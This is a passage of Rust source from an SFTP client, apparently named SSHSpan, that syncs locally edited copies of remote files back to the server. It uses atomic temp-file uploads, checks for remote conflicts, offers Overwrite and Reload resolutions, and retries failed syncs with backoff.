    /// It is not; why.
    Failed(String),
    /// Not uploaded: held back for the user to decide.
    Conflict {
        name: String,
        conflict: PendingConflict,
    },
    /// The local copy was replaced by the server's version.
    Reloaded,
}

/// The payload of the `sftp-edit-sync` event.
fn edit_sync_event(
    session_id: &str,
    edit_id: &str,
    remote: &str,
    outcome: &SyncOutcome,
) -> serde_json::Value {
    let mut event = serde_json::json!({
        "sessionId": session_id, "editId": edit_id, "remote": remote,
    });
    let fields = match outcome {
        SyncOutcome::Uploaded => serde_json::json!({ "ok": true }),
        SyncOutcome::Failed(error) => serde_json::json!({ "ok": false, "error": error }),
        SyncOutcome::Conflict { name, conflict } => serde_json::json!({
            "ok": false,
            "conflict": true,
            "conflictId": conflict.id,
            "reason": conflict.reason.as_str(),
            "error": match conflict.reason {
                ConflictReason::Changed => format!(
                    "{name} changed on the server since you opened it - choose Overwrite or Reload."
                ),
                ConflictReason::Deleted => format!(
                    "{name} was deleted on the server since you opened it - choose Overwrite to put your copy back, or close it."
                ),
                ConflictReason::Unverifiable => format!(
                    "SSHSpan cannot tell whether {name} changed on the server (the server reports neither its size nor its time, and the file is too large to compare) - choose Overwrite or Reload."
                ),
            },
            "remoteSize": conflict.remote.size,
            "remoteModifiedMs": conflict.remote.mtime.map(|s| i64::from(s) * 1000),
        }),
        SyncOutcome::Reloaded => serde_json::json!({ "ok": true, "reloaded": true }),
    };
    if let (Some(event), Some(fields)) = (event.as_object_mut(), fields.as_object()) {
        event.extend(fields.clone());
    }
    event
}

/// What the user chose for an edit whose remote file changed meanwhile.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum EditResolution {
    /// Upload the local copy over the server's version.
    Overwrite,
    /// Replace the local copy with the server's version.
    Reload,
}

impl EditResolution {
    fn parse(action: &str) -> Result<Self, String> {
        match action {
            "overwrite" => Ok(Self::Overwrite),
            "reload" => Ok(Self::Reload),
            other => Err(format!(
                "Unknown action {other:?} - expected \"overwrite\" or \"reload\"."
            )),
        }
    }
}

/// The message when the renderer refers to an edit session that has ended.
const EDIT_SESSION_ENDED: &str =
    "This edit session has ended (closed, or the vault was locked) - open the file again.";

/// SHA-256 (hex) of a local file, read off the async runtime.
async fn sha256_file(path: &std::path::Path) -> std::io::Result<String> {
    let path = path.to_path_buf();
    tokio::task::spawn_blocking(move || {
        use sha2::{Digest, Sha256};
        let mut file = std::fs::File::open(&path)?;
        let mut hasher = Sha256::new();
        std::io::copy(&mut file, &mut hasher)?;
        Ok(format!("{:x}", hasher.finalize()))
    })
    .await
    .map_err(std::io::Error::other)?
}

/// What one upload of an edited file wrote.
#[derive(Debug, Clone, Copy)]
struct EditUpload {
    bytes: u64,
    /// The new file as LSTAT saw it just before it was renamed into place -
    /// the baseline later saves are compared with (taken before the rename,
    /// so a change made right after it is still noticed).
    stamp: RemoteStamp,
}

/// Upload an edited local file over `target` without ever truncating the live
/// remote file: the bytes go to a temporary file next to it, are checked, and
/// only then renamed into place. The old code opened `target` itself with
/// CREATE|TRUNCATE and never closed it, so a connection drop mid-sync left a
/// TRUNCATED remote file while the editor showed a saved one.
///
/// The temporary name is `<target>.sshspan-tmp-<random>` - fresh for every
/// save, so nothing can be planted for it - and it is created EXCLUSIVELY: it
/// used to be the fixed `<target>.sshspan-tmp`, opened with CREATE|TRUNCATE,
/// so a link planted there by another user of a shared folder was written
/// THROUGH (into its target), a planted file was truncated, and the rename
/// then deleted the real file and put the link in its place.
///
/// On any failure before the swap the temporary file this call created is
/// removed (if the server refuses even that, the error says where the
/// leftover is) and the original is untouched; if the swap itself fails the
/// error says where the new content is. `mode` (the permission bits the
/// remote file had when it was opened) is put back on the new file - a
/// rename replaces the inode, and an executable script must stay executable.
///
/// `tmp` is the temporary name to use - fresh from [`edit_temp_name`]: the
/// edit session picks it, so it knows which file a failed swap left (see
/// [`EditSync::upload`]).
async fn upload_edited_file_as(
    sftp: &crate::sftp::session::SftpSession,
    local: &std::path::Path,
    target: &str,
    mode: Option<u32>,
    tmp: &str,
) -> Result<EditUpload, String> {
    use russh_sftp::protocol::OpenFlags;
    use tokio::io::AsyncWriteExt;

    let lf = tokio::fs::File::open(local)
        .await
        .map_err(|e| format!("could not read the saved file: {e}"))?;
    let tmp = tmp.to_string();
    // EXCLUSIVE: an existing name is never truncated or written through, and
    // it is not ours - it is never removed either.
    let mut rf = match sftp
        .open_with_flags(
            &tmp,
            OpenFlags::CREATE | OpenFlags::EXCLUDE | OpenFlags::WRITE,
        )
        .await
    {
        Ok(rf) => rf,
        Err(_) if sftp.symlink_metadata(&tmp).await.is_ok() => {
            return Err(format!(
                "A temporary file is in the way: {tmp} already exists on the server. Nothing \
                 was changed - move or delete it, then save again."
            ))
        }
        Err(e) => return Err(format!("could not create {tmp}: {}", sftp_error_detail(e))),
    };

    // Stage a COMPLETE copy.
    let staged: Result<u64, String> = async {
        let copied = tokio::io::copy_buf(
            &mut tokio::io::BufReader::with_capacity(256 * 1024, lf),
            &mut rf,
        )
        .await
        .map_err(|e| format!("upload failed: {e}"))?;
        // `copy` returning Ok only means the writes were QUEUED: russh-sftp
        // reports a rejected write when the pending acknowledgements are
        // drained (flush) and the CLOSE status on shutdown - the old code did
        // neither, so a failed write looked like success.
        rf.flush()
            .await
            .map_err(|e| format!("upload failed: {e}"))?;
        rf.shutdown()
            .await
            .map_err(|e| format!("upload did not finish cleanly: {e}"))?;
        Ok(copied)
    }
    .await;
    // An error in copy or flush exits BEFORE shutdown sent CLOSE; close that
    // handle and wait for its response before deleting the temp file. On
    // Win32-OpenSSH it cannot be deleted while our handle is open. (`File`'s
    // Drop only queues a CLOSE without awaiting it.) A second CLOSE when the
    // error came after shutdown is harmless and is answered as "unknown
    // handle" - the first CLOSE already released it.
    if staged.is_err() {
        if let Err(e) = rf.close().await {
            // `close` consumes the handle: if a pending write acknowledgement
            // made shutdown fail before CLOSE, its Drop queues the CLOSE
            // before the REMOVE below (requests on a channel are ordered).
            log::debug!("[sshspan-sftp] close of failed edit temp {tmp}: {e}");
        }
    } else {
        drop(rf);
    }
    let copied = match staged {
        Ok(copied) => copied,
        Err(e) => {
            // Nothing replaced anything yet: delete the partial copy. If even
            // that is refused, say where the leftover is instead of leaving it
            // on the server unannounced.
            return Err(match remove_edit_temp(sftp, &tmp).await {
                Ok(()) => e,
                Err(rm) => format!("{e} (temp file left at {tmp}: {})", sftp_error_detail(rm)),
            });
        }
    };
    // Prove it is whole - and still the regular file this call wrote: LSTAT,
    // never STAT (which follows a link swapped in after the CLOSE). A file
    // that is no longer ours is left alone.
    let written = regular_file_attrs(sftp, &tmp, Some(copied))
        .await
        .map_err(|why| format!("{why}, so {target} was not replaced"))?;
    // A server that reports no size cannot be checked here; the flush and
    // the CLOSE above already confirmed every write.
    if written.size.is_some_and(|size| size != copied) {
        let short = format!(
            "{tmp} holds {} of {copied} bytes",
            written.size.unwrap_or_default()
        );
        return Err(match remove_edit_temp(sftp, &tmp).await {
            Ok(()) => short,
            Err(rm) => format!(
                "{short} (temp file left at {tmp}: {})",
                sftp_error_detail(rm)
            ),
        });
    }

    if let Some(mode) = mode {
        let attrs = russh_sftp::protocol::FileAttributes {
            permissions: Some(mode),
            ..Default::default()
        };
        if let Err(e) = sftp.set_metadata(&tmp, attrs).await {
            // Best effort: some servers refuse SETSTAT. The edit still goes in.
            log::warn!("[sshspan-sftp] could not restore mode {mode:o} on {tmp}: {e}");
        }
    }
    // The swap. If it fails the new content is complete at `tmp` (and the
    // original may be gone if only the second half of the retry failed), so
    // the temp file is KEPT and the message says where it is.
    crate::sftp::queue::rename_over(sftp, &tmp, target, Some(copied))
        .await
        .map_err(|d| format!("could not replace {target}: {d} (the saved content is at {tmp})"))?;
    Ok(EditUpload {
        bytes: copied,
        stamp: RemoteStamp::of(&written),
    })
}

/// [`upload_edited_file_as`] with a fresh temporary name.
#[cfg(all(test, unix))]
async fn upload_edited_file(
    sftp: &crate::sftp::session::SftpSession,
    local: &std::path::Path,
    target: &str,
    mode: Option<u32>,
) -> Result<EditUpload, String> {
    upload_edited_file_as(sftp, local, target, mode, &edit_temp_name(target)).await
}

/// A fresh name for an edit upload's temporary file next to `target`.
fn edit_temp_name(target: &str) -> String {
    format!(
        "{target}{EDIT_TMP_SUFFIX}-{}",
        uuid::Uuid::new_v4().simple()
    )
}

/// Delete an edit upload's temporary remote file AFTER its handle is closed.
/// One short retry if the v3 status could mean a Windows sharing violation:
/// OpenSSH maps EACCES to PermissionDenied and other errors to Failure; v3
/// does not carry the underlying Win32 error number. A permanent refusal is
/// still reported with the leftover's path.
async fn remove_edit_temp(
    sftp: &crate::sftp::session::SftpSession,
    path: &str,
) -> Result<(), russh_sftp::client::error::Error> {
    use russh_sftp::protocol::StatusCode;
    match sftp.remove_file(path).await {
        Err(e) if sftp_status(&e, &[StatusCode::PermissionDenied, StatusCode::Failure]) => {
            tokio::time::sleep(std::time::Duration::from_millis(100)).await;
            sftp.remove_file(path).await
        }
        other => other,
    }
}

/// One live edit session: the staged copy, the remote file it syncs back to,
/// and what the session knows about both.
pub(crate) struct EditSync {
    sftp: Arc<crate::sftp::session::SftpSession>,
    session_id: String,
    /// The renderer's handle on this session (events, `sftp_edit_resolve`).
    edit_id: String,
    /// The path the user opened: what events and the registry are keyed by.
    remote: String,
    /// What is actually written: `remote` with symbolic links resolved, so
    /// editing through a link updates the file it points at instead of
    /// replacing the link with a regular file.
    target: String,
    /// The local copy the editor works on.
    staged: Arc<crate::sftp::StagedCopy>,
    /// The remote file's permission bits when it was opened.
    mode: Option<u32>,
    emit: Arc<dyn Fn(serde_json::Value) + Send + Sync>,
    stopped: std::sync::atomic::AtomicBool,
    /// "Stop editing" checks deciding about this edit now ([`ClosingMark`]):
    /// while one runs, the edit is not handed to another open - the stop
    /// could end it and delete the copy that open's editor was just given.
    closing: std::sync::atomic::AtomicUsize,
    debounce: EditDebounce,
    /// Sync-backs and resolutions of one file never overlap: two writers on
    /// the same temporary path would interleave.
    upload_lock: tokio::sync::Mutex<()>,
    /// The remote file as of the last time this session agreed with it.
    baseline: std::sync::Mutex<RemoteStamp>,
    /// SHA-256 of the content the server holds as far as this session knows
    /// (`None`: unknown, so the next save uploads).
    synced: std::sync::Mutex<Option<String>>,
    /// The conflict reported to the user and not resolved yet.
    pending: std::sync::Mutex<Option<PendingConflict>>,
    /// Sync-backs that did not go through (see [`Self::on_change`]).
    retry: SyncRetry,
}

impl EditSync {
    pub(crate) fn edit_id(&self) -> &str {
        &self.edit_id
    }

    /// The edit ended (closed, session gone, vault locked): no more uploads,
    /// and the staged copy is discarded.
    pub(crate) fn end(&self) {
        self.stopped.store(true, Ordering::SeqCst);
        self.staged.discard();
    }

    fn is_stopped(&self) -> bool {
        self.stopped.load(Ordering::SeqCst)
    }

    /// Whether a "Stop editing" is deciding about this edit now.
    fn is_closing(&self) -> bool {
        self.closing.load(Ordering::SeqCst) > 0
    }

    /// Whether the staged copy holds anything the server does not have, as
    /// far as this session knows: its content against the last synced hash
    /// (what was downloaded, uploaded or reloaded). That covers a save still
    /// inside the debounce, one that failed or was held back as a conflict,
    /// and one whose watcher event was lost. `Err` (why) when it cannot be
    /// told: the copy cannot be read, or what the server holds is not known.
    /// An edit that has ended has nothing left to keep. The caller holds
    /// `upload_lock`.
    async fn unsynced_changes(&self) -> Result<bool, String> {
        if self.is_stopped() {
            return Ok(false);
        }
        let Some(_open) = self.staged.open_handle() else {
            return Ok(false);
        };
        let local = sha256_file(self.staged.path())
            .await
            .map_err(|e| e.to_string())?;
        let synced = self.synced.lock().unwrap().clone();
        match synced {
            Some(synced) => Ok(synced != local),
            None => Err("what the server holds is not known".to_string()),
        }
    }

    /// The file name the user sees in messages.
    fn display_name(&self) -> &str {
        self.remote.rsplit('/').next().unwrap_or(&self.remote)
    }

    fn report(&self, outcome: &SyncOutcome) {
        (self.emit)(edit_sync_event(
            &self.session_id,
            &self.edit_id,
            &self.remote,
            outcome,
        ));
    }

    /// React to what the watcher saw. A rescan (the watcher's queue
    /// overflowed and events were lost - notify 7 reports that as an event
    /// with the Rescan flag, not as an error) is handled like a save: the
    /// staged file is hashed and compared with what the server holds, so a
    /// save lost in the overflow still syncs, and nothing is sent when
    /// nothing changed.
    async fn react(self: Arc<Self>, verdict: WatchVerdict) {
        match verdict {
            WatchVerdict::Save => {
                // A save always gets an attempt (see `on_change`).
                self.retry.save_seen.store(true, Ordering::SeqCst);
                self.on_change().await
            }
            WatchVerdict::Rescan => self.on_change().await,
            WatchVerdict::Unrelated => {}
        }
    }

    /// A change to the staged file was seen (or a rescan asked for a look):
    /// once the burst settles, sync it once and report the outcome (success
    /// AND failure). Nothing is sent when the file holds what the server
    /// already has (an unchanged save, the rewrite a Reload makes, a rescan
    /// with nothing new). Nothing is sent over a remote change made since the
    /// session last agreed with the server, or over a file deleted there: that
    /// is held back as a conflict for the user to settle
    /// ([`sftp_edit_resolve`]) - and a check that fails is an error, never a
    /// blind upload.
    ///
    /// Accepted race: the remote file is checked and THEN uploaded, so a
    /// change that lands in the one round trip between the two is
    /// overwritten (SFTP v3 has no conditional write).
    ///
    /// A sync that fails is reported once. A rescan (the periodic check, or
    /// a watcher overflow) tries content that has been neither synced nor
    /// tried, and content whose attempt failed only once a quiet retry is due
    /// ([`QuietRetry`]: a minute, then twice as long each time, 15 minutes at
    /// most). It used to retry a failing save every half minute, with an
    /// error event each time - and, when the swap was refused, another full
    /// temporary copy on the server each time; then never again, so a
    /// save the watcher missed stayed unsynced after its cause was gone. A
    /// quiet retry reports only a changed outcome - it went in,
    /// or a conflict - never the same failure again, and removes the
    /// temporary file the last attempt kept before making another. A save the
    /// watcher saw always gets its attempt (and its event).
    async fn on_change(self: Arc<Self>) {
        let Some(generation) = self.debounce.settle().await else {
            return; // a newer change will upload
        };
        if self.is_stopped() {
            return;
        }
        let _turn = self.upload_lock.lock().await;
        // The previous upload may have been running while newer saves queued
        // up behind it; only the newest still has work to do.
        if !self.debounce.is_current(generation) || self.is_stopped() {
            return;
        }
        let Some(_open) = self.staged.open_handle() else {
            return;
        };
        let saved = self.retry.save_seen.swap(false, Ordering::SeqCst);
        let local_hash = match sha256_file(self.staged.path()).await {
            Ok(hash) => hash,
            Err(e) => {
                let why = format!("could not read the saved file: {e}");
                return self.failed(saved, false, None, why);
            }
        };
        if self.synced.lock().unwrap().as_deref() == Some(local_hash.as_str()) {
            return;
        }
        let quiet = !saved && self.already_failed(&local_hash);
        if quiet && !self.quiet_retry_due() {
            return;
        }
        match self.check_remote().await {
            Check::Agrees => {}
            Check::Failed(why) => return self.failed(saved, quiet, Some(local_hash), why),
            Check::Differs(differs) => {
                log::info!(
                    "[sshspan-sftp] {} {} on the server since it was opened on {}; not syncing",
                    self.remote,
                    differs.reason.as_str(),
                    self.session_id
                );
                if let Some(conflict) = self.hold_back(differs, &local_hash) {
                    self.report(&SyncOutcome::Conflict {
                        name: self.display_name().to_string(),
                        conflict,
                    });
                }
                return;
            }
        }
        match self.upload(local_hash.clone()).await {
            Ok(()) => self.report(&SyncOutcome::Uploaded),
            Err(e) => self.failed(saved, quiet, Some(local_hash), e),
        }
    }

    /// Whether the quiet retry of the failed content is due.
    fn quiet_retry_due(&self) -> bool {
        self.retry
            .quiet
            .lock()
            .unwrap()
            .due
            .is_some_and(|due| std::time::Instant::now() >= due)
    }

    /// Whether `local_hash` is the content of the last failed attempt.
    fn already_failed(&self, local_hash: &str) -> bool {
        self.retry
            .failure
            .lock()
            .unwrap()
            .as_ref()
            .is_some_and(|f| f.local.as_deref() == Some(local_hash))
    }

    /// A sync-back that did not go through: remembered, a quiet retry
    /// scheduled (the wait doubles while the same content keeps failing), and
    /// reported - unless a rescan met exactly the failure already reported,
    /// or it was a quiet retry (`quiet`), which reports only a changed
    /// outcome (the failure text names a fresh temporary file every time, so
    /// "the same failure" cannot be told by its text). A save the watcher saw
    /// (`saved`) always reports.
    fn failed(&self, saved: bool, quiet: bool, local: Option<String>, error: String) {
        let failure = FailedSync { local, error };
        let (repeat, same_content) = {
            let mut last = self.retry.failure.lock().unwrap();
            let repeat = last.as_ref() == Some(&failure);
            let same_content =
                failure.local.is_some() && last.as_ref().is_some_and(|f| f.local == failure.local);
            *last = Some(failure.clone());
            (repeat, same_content)
        };
        {
            let mut retry = self.retry.quiet.lock().unwrap();
            retry.wait = if same_content {
                (retry.wait * 2).max(retry.first).min(retry.max)
            } else {
                retry.first
            };
            retry.due = Some(std::time::Instant::now() + retry.wait);
        }
        if saved || (!quiet && !repeat) {
            self.report(&SyncOutcome::Failed(failure.error));
        }
    }

    /// The remote file as it is now.
    async fn remote_now(&self) -> RemoteNow {
        use russh_sftp::protocol::StatusCode;
        match self.sftp.metadata(&self.target).await {
            Ok(md) => RemoteNow::Present(RemoteStamp::of(&md)),
            Err(e) if sftp_status(&e, &[StatusCode::NoSuchFile]) => RemoteNow::Deleted,
            Err(e) => RemoteNow::Failed(sftp_error_detail(e)),
        }
    }

    /// How the remote file compares with what the session last agreed with.
    /// A server that reports neither size nor time is compared by content
    /// (SHA-256, up to [`EDIT_COMPARE_MAX_BYTES`]; a larger file cannot be
    /// compared and is a conflict the user settles).
    async fn check_remote(&self) -> Check {
        let name = self.display_name();
        let now = match self.remote_now().await {
            RemoteNow::Present(now) => now,
            RemoteNow::Deleted => {
                return Check::Differs(Differs {
                    reason: ConflictReason::Deleted,
                    remote: RemoteStamp::default(),
                    remote_sha256: None,
                })
            }
            RemoteNow::Failed(why) => {
                return Check::Failed(format!(
                    "Could not check {name} on the server before syncing ({why}), so your save \
                     was not uploaded. Save again to retry."
                ))
            }
        };
        if now.size.is_some() || now.mtime.is_some() {
            return if now == *self.baseline.lock().unwrap() {
                Check::Agrees
            } else {
                Check::Differs(Differs {
                    reason: ConflictReason::Changed,
                    remote: now,
                    remote_sha256: None,
                })
            };
        }
        let synced = self.synced.lock().unwrap().clone();
        match remote_sha256_capped(&self.sftp, &self.target, EDIT_COMPARE_MAX_BYTES).await {
            Ok(Some(hash)) if synced.as_deref() == Some(hash.as_str()) => Check::Agrees,
            Ok(hash) => Check::Differs(Differs {
                reason: if hash.is_some() && synced.is_some() {
                    ConflictReason::Changed
                } else {
                    ConflictReason::Unverifiable
                },
                remote: now,
                remote_sha256: hash,
            }),
            Err(why) => Check::Failed(format!(
                "Could not compare {name} with the server before syncing ({why}), so your save \
                 was not uploaded. Save again to retry."
            )),
        }
    }

    /// Whether the remote file changed again since `pending` was reported -
    /// neither as reported nor back to what the session last agreed with -
    /// and how (the fresh conflict). Compared by size and time, or by content
    /// on a server that reports neither (the re-check used to compare the
    /// empty size and time, so an Overwrite went over a second change).
    async fn changed_since(&self, pending: &PendingConflict) -> Result<Option<Differs>, String> {
        let baseline = *self.baseline.lock().unwrap();
        let changed = |reason, remote, remote_sha256| {
            Some(Differs {
                reason,
                remote,
                remote_sha256,
            })
        };
        Ok(match self.remote_now().await {
            RemoteNow::Failed(why) => return Err(why),
            RemoteNow::Deleted if pending.reason == ConflictReason::Deleted => None,
            RemoteNow::Deleted => changed(ConflictReason::Deleted, RemoteStamp::default(), None),
            RemoteNow::Present(now) if pending.reason == ConflictReason::Deleted => {
                changed(ConflictReason::Changed, now, None)
            }
            RemoteNow::Present(now) if now.size.is_none() && now.mtime.is_none() => {
                let hash =
                    remote_sha256_capped(&self.sftp, &self.target, EDIT_COMPARE_MAX_BYTES).await?;
                let synced = self.synced.lock().unwrap().clone();
                if hash == pending.remote_sha256 || (hash.is_some() && hash == synced) {
                    None
                } else if hash.is_some() {
                    changed(ConflictReason::Changed, now, hash)
                } else {
                    changed(ConflictReason::Unverifiable, now, None)
                }
            }
            RemoteNow::Present(now) if now == pending.remote || now == baseline => None,
            RemoteNow::Present(now) => changed(ConflictReason::Changed, now, None),
        })
    }

    /// Record a conflict as the pending one - keeping its id while the remote
    /// file stays as reported - and return it for an event; `None` when
    /// exactly this was already reported for this local content (a periodic
    /// rescan must not repeat the same message every half minute).
    fn hold_back(&self, differs: Differs, local_hash: &str) -> Option<PendingConflict> {
        let mut pending = self.pending.lock().unwrap();
        if let Some(p) = pending.as_mut() {
            if p.reason == differs.reason
                && p.remote == differs.remote
                && p.remote_sha256 == differs.remote_sha256
            {
                if p.local == local_hash {
                    return None;
                }
                p.local = local_hash.to_string();
                return Some(p.clone());
            }
        }
        let conflict = PendingConflict {
            id: uuid::Uuid::new_v4().to_string(),
            reason: differs.reason,
            remote: differs.remote,
            remote_sha256: differs.remote_sha256,
            local: local_hash.to_string(),
        };
        *pending = Some(conflict.clone());
        Some(conflict)
    }

    /// Upload the staged copy (whose content hashes to `local_hash`) over the
    /// remote file; the result becomes what the session agrees with (the new
    /// file's stamp as seen just before it was renamed into place) and any
    /// pending conflict or failure is settled. A temporary file an earlier
    /// failed swap left is removed first, so an edit never leaves more than
    /// one, and one this attempt leaves is remembered. The caller holds
    /// `upload_lock` and a handle on the staged copy.
    async fn upload(&self, local_hash: String) -> Result<(), String> {
        self.remove_kept_temp().await?;
        let tmp = edit_temp_name(&self.target);
        let result = upload_edited_file_as(
            &self.sftp,
            self.staged.path(),
            &self.target,
            self.mode,
            &tmp,
        )
        .await;
        match result {
            Ok(up) => {
                log::info!(
                    "[sshspan-sftp] synced back {} ({} bytes) on {}",
                    self.remote,
                    up.bytes,
                    self.session_id
                );
                *self.baseline.lock().unwrap() = up.stamp;
                *self.synced.lock().unwrap() = Some(local_hash);
                *self.pending.lock().unwrap() = None;
                *self.retry.failure.lock().unwrap() = None;
                {
                    let mut retry = self.retry.quiet.lock().unwrap();
                    retry.wait = std::time::Duration::ZERO;
                    retry.due = None;
                }
                Ok(())
            }
            Err(e) => {
                log::warn!(
                    "[sshspan-sftp] sync of {} on {} failed: {e}",
                    self.remote,
                    self.session_id
                );
                // A failed swap keeps the new content at `tmp` (so does a
                // cleanup the server refused).
                if self.sftp.symlink_metadata(&tmp).await.is_ok() {
                    *self.retry.kept_temp.lock().unwrap() = Some(tmp);
                }
                Err(e)
            }
        }
    }

    /// Remove the temporary file a failed swap left, if there is one. If the
    /// server refuses, nothing is uploaded: that would leave a second one.
    async fn remove_kept_temp(&self) -> Result<(), String> {
        use russh_sftp::protocol::StatusCode;
        let kept = self.retry.kept_temp.lock().unwrap().clone();
        let Some(tmp) = kept else {
            return Ok(());
        };
        match remove_edit_temp(&self.sftp, &tmp).await {
            Ok(()) => {}
            Err(e) if sftp_status(&e, &[StatusCode::NoSuchFile]) => {}
            Err(e) => {
                return Err(format!(
                    "The temporary file the last attempt left, {tmp}, could not be removed ({}), \
                     so nothing was uploaded - remove it, then save again.",
                    sftp_error_detail(e)
                ))
            }
        }
        *self.retry.kept_temp.lock().unwrap() = None;
        Ok(())
    }

    /// Carry out what the user chose for the PENDING conflict `conflict_id`:
    /// upload the local copy over the server's version, or replace the local
    /// copy with it. Either way the session then agrees with the server again
    /// and the conflict is settled. A resolve with no conflict pending, or for
    /// a conflict a newer one replaced, is refused. Overwrite first checks the
    /// server again: if the file is no longer as the conflict reported it
    /// (someone saved again meanwhile), nothing is uploaded - a FRESH conflict
    /// is reported and returned instead. A success is also reported as an
    /// `sftp-edit-sync` event; a failure only as the error.
    async fn resolve(
        self: Arc<Self>,
        conflict_id: &str,
        action: EditResolution,
    ) -> Result<serde_json::Value, String> {
        use russh_sftp::protocol::StatusCode;
        let _turn = self.upload_lock.lock().await;
        if self.is_stopped() {
            return Err(EDIT_SESSION_ENDED.to_string());
        }
        let Some(_open) = self.staged.open_handle() else {
            return Err(EDIT_SESSION_ENDED.to_string());
        };
        let pending = match self.pending.lock().unwrap().clone() {
            None => return Err("There is no conflict to resolve for this file.".to_string()),
            Some(p) if p.id != conflict_id => {
                return Err(
                    "That conflict was replaced by a newer one - choose again on the \
                     newest message."
                        .to_string(),
                )
            }
            Some(p) => p,
        };
        let name = self.display_name().to_string();
        let (action_name, outcome) = match action {
            EditResolution::Overwrite => {
                let local_hash = sha256_file(self.staged.path())
                    .await
                    .map_err(|e| format!("Could not read your copy of {name}: {e}"))?;
                let fresh = self.changed_since(&pending).await.map_err(|why| {
                    format!("Could not check {name} on the server ({why}); nothing was uploaded.")
                })?;
                if let Some(differs) = fresh {
                    let conflict = self
                        .hold_back(differs, &local_hash)
                        .unwrap_or_else(|| pending.clone());
                    let outcome = SyncOutcome::Conflict {
                        name: name.clone(),
                        conflict,
                    };
                    self.report(&outcome);
                    return Ok(edit_sync_event(
                        &self.session_id,
                        &self.edit_id,
                        &self.remote,
                        &outcome,
                    ));
                }
                self.upload(local_hash).await?;
                ("overwrite", SyncOutcome::Uploaded)
            }
            EditResolution::Reload => {
                if let Err(e) = self.sftp.metadata(&self.target).await {
                    return Err(if sftp_status(&e, &[StatusCode::NoSuchFile]) {
                        format!(
                            "{name} was deleted on the server, so there is nothing to reload - \
                             choose Overwrite to put your copy back."
                        )
                    } else {
                        format!(
                            "Could not read {name} on the server: {}",
                            sftp_error_detail(e)
                        )
                    });
                }
                let local = self.staged.path().display().to_string();
                let downloaded = download_to_hashed(&self.sftp, &self.target, &local)
                    .await
                    .map_err(|e| e.0)?;
                #[cfg(test)]
                tests::run_reload_hook(&self.edit_id);
                // The STAT the download was based on (taken before its first
                // read) and the hash of the bytes it WROTE - not of the file
                // as it is now: an editor save landing right after the rename
                // must still count as a change to upload.
                *self.baseline.lock().unwrap() = downloaded.stamp;
                *self.synced.lock().unwrap() = Some(downloaded.sha256);
                *self.pending.lock().unwrap() = None;
                *self.retry.failure.lock().unwrap() = None;
                ("reload", SyncOutcome::Reloaded)
            }
        };
        self.report(&outcome);
        let stamp = *self.baseline.lock().unwrap();
        Ok(serde_json::json!({
            "ok": true,
            "editId": self.edit_id,
            "action": action_name,
            "remoteSize": stamp.size,
            "remoteModifiedMs": stamp.mtime.map(|s| i64::from(s) * 1000),
        }))
    }
}

/// Download a remote file to a temp location, start watching it, and hand the
/// path back with the session's `editId`. The renderer opens it with the
/// system default app (opener); on every local save the watcher syncs it back
/// to the remote path and reports the outcome with an `sftp-edit-sync` event
/// (success AND failure - a failed sync used to be swallowed, leaving the
/// editor showing a saved file whose upload never landed).
///
/// A save does not overwrite a remote change made since the download (or the
/// last sync-back): the remote file's size and modification time are compared
/// first, and a difference - or the file deleted on the server - is reported
/// as a conflict (`conflict: true`, with a `conflictId`) for the user to
/// settle with [`sftp_edit_resolve`] - Overwrite or Reload. The check and the
/// upload are two steps: a change landing in the one round trip between them
/// is overwritten (accepted - SFTP v3 has no conditional write).
///
/// Opening a file that is already open for editing in this session returns
/// that edit (same `editId` and local copy, `reused: true`) instead of
/// starting a second one - except while a "Stop editing" of it is deciding,
/// which is refused: `"<name> is being closed - try again when it has
/// stopped."` (see [`reuse_open_edit`]).
#[tauri::command]
pub async fn sftp_open_for_edit(
    app: AppHandle,
    session_id: String,
    remote: String,
) -> CmdResult<serde_json::Value> {
    use tauri::Emitter;
    let generation = crate::commands::capture_vault_generation(&app)?;
    let sftp = sftp_from_session(&app, &session_id)?;
    let app_for_events = app.clone();
    let emit: Arc<dyn Fn(serde_json::Value) + Send + Sync> = Arc::new(move |payload| {
        let _ = app_for_events.emit("sftp-edit-sync", payload);
    });
    let edits = app.state::<EditRegistry>();
    let opened = open_for_edit_in(
        &edits,
        sftp,
        session_id.clone(),
        remote,
        edit_temp_dir(),
        emit,
    )
    .await?;
    // A lock ends all edits, but this one could come after it.
    if let Err(locked) = crate::commands::require_generation_current(&app, generation) {
        edits.stop_all_for_session(&session_id);
        return Err(locked);
    }
    Ok(opened)
}

/// [`sftp_open_for_edit`] without the `AppHandle`: the registry, the
/// session's SFTP channel, the folder to stage in and where events go.
async fn open_for_edit_in(
    edit_registry: &EditRegistry,
    sftp: Arc<crate::sftp::session::SftpSession>,
    session_id: String,
    remote: String,
    temp_dir: PathBuf,
    emit: Arc<dyn Fn(serde_json::Value) + Send + Sync>,
) -> CmdResult<serde_json::Value> {
    let file_name = remote.rsplit('/').next().unwrap_or("file").to_string();
    if file_name.is_empty() {
        return Err(CmdError("Cannot edit a directory path.".into()));
    }
    let key = format!("{session_id}:{remote}");
    if let Some(open) = edit_registry
        .live_for_key(&key)
        .filter(|open| edit_is_usable(open))
    {
        return reuse_open_edit(&open, &remote);
    }
    // Best-effort prune of staged copies left behind by crashed/killed
    // sessions (only files directly inside sshspan-edit, older than a day).
    crate::sftp::prune_stale_stage_files(&temp_dir, STAGE_FILE_MAX_AGE);
    // Unpredictable staged name: the file can hold secret remote contents,
    // so its path must not be guessable by other local users (the dir is
    // 0700, this is defense in depth for the pre-existing-dir case).
    let local = edit_stage_path(
        &temp_dir,
        &session_id,
        &file_name,
        &SensitiveLocations::current(),
    )
    .map_err(CmdError)?;

    let StagedEdit {
        baseline,
        mode,
        target,
        synced,
    } = stage_for_edit(&sftp, &remote, &local)
        .await
        .map_err(CmdError)?;
    let local_str = local.display().to_string();

    let edit_id = uuid::Uuid::new_v4().to_string();
    let sync = Arc::new(EditSync {
        sftp: sftp.clone(),
        session_id: session_id.clone(),
        edit_id: edit_id.clone(),
        remote: remote.clone(),
        target,
        staged: crate::sftp::StagedCopy::new(local.clone()),
        mode,
        emit,
        stopped: std::sync::atomic::AtomicBool::new(false),
        closing: std::sync::atomic::AtomicUsize::new(0),
        debounce: EditDebounce::new(EDIT_DEBOUNCE),
        upload_lock: tokio::sync::Mutex::new(()),
        baseline: std::sync::Mutex::new(baseline),
        synced: std::sync::Mutex::new(synced),
        pending: std::sync::Mutex::new(None),
        retry: SyncRetry::default(),
    });
    let watcher = match edit_watcher(&sync, &local) {
        Ok(watcher) => watcher,
        Err(e) => {
            sync.end();
            return Err(e);
        }
    };

    // Two opens of one file can race through the download: the first to get
    // here keeps its session and the other caller gets that one (its own
